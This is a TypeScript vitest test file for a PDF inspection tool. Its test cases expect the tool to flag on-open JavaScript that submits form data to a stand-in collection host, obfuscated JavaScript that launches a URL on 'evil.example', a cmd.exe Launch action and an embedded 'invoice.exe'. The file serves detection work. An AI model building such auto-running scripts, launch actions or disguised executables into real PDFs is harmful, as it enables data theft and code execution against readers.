import { describe, it, expect } from 'vitest';
import { existsSync, readFileSync } from 'node:fs';
import { execFileSync } from 'node:child_process';
import { join } from 'node:path';
import { inspectPdf } from './pdf';

const T = join(__dirname, 'testdata');
const load = (f: string) => inspectPdf(new Uint8Array(readFileSync(f)));
const RECEIPT = '/home/r1/Downloads/Receipt-2184-1482.pdf';

describe('PDF inspection (test files checked with poppler: pdfinfo -js, pdfdetach -list)', () => {
  it('finds JavaScript that runs on open, the form submission inside it, and links', async () => {
    const r = await load(join(T, 'js-open.pdf'));
    expect(r.javascript.map((j) => j.code)).toEqual(["app.alert('opened'); this.submitForm('https://collect.example/x');"]);
    expect(r.findings.find((f) => f.id === 'pdf-js')?.severity).toBe('high');
    expect(r.uris).toEqual(['https://example.org/help']);
    expect(r.pages).toBe(1);
  });
  it('finds JavaScript in a compressed stream behind an escaped name', async () => {
    const r = await load(join(T, 'js-hidden.pdf'));
    expect(r.javascript.map((j) => j.code)).toEqual(['var h = "hidden"; app.launchURL("https://evil.example/");']);
    expect(r.findings.map((f) => f.id)).toContain('pdf-obfuscated-names');
  });
  it('finds JavaScript inside an object stream', async () => {
    const r = await load(join(T, 'js-objstm.pdf'));
    expect(r.objectStreams).toBe(1);
    expect(r.version).toBe('1.5');
    expect(r.javascript.map((j) => j.code)).toEqual(["app.alert('from object stream');"]);
  });
  it('finds launch actions and embedded programs', async () => {
    const r = await load(join(T, 'launch-embed.pdf'));
    expect(r.launch[0]).toContain('cmd.exe');
    expect(r.openAction[0]).toContain('/S /Launch');
    expect(r.embeddedFiles).toEqual(['invoice.exe']);
    expect(r.findings.find((f) => f.id === 'pdf-embedded')?.severity).toBe('high');
    expect(r.findings.find((f) => f.id === 'pdf-launch')?.severity).toBe('high');
  });
  it.skipIf(!existsSync(RECEIPT))('a real receipt: same pages and version as pdfinfo, no scripts or attachments', async () => {
    const info = execFileSync('pdfinfo', [RECEIPT], { encoding: 'utf8' });
    const r = await load(RECEIPT);
    expect(r.pages).toBe(Number(/Pages:\s+(\d+)/.exec(info)![1]));
    expect(r.version).toBe(/PDF version:\s+([\d.]+)/.exec(info)![1]);
    expect(r.javascript).toEqual([]);
    expect(r.embeddedFiles).toEqual([]);
    expect(r.findings.filter((f) => f.severity === 'high' || f.severity === 'medium')).toEqual([]);
  });
});
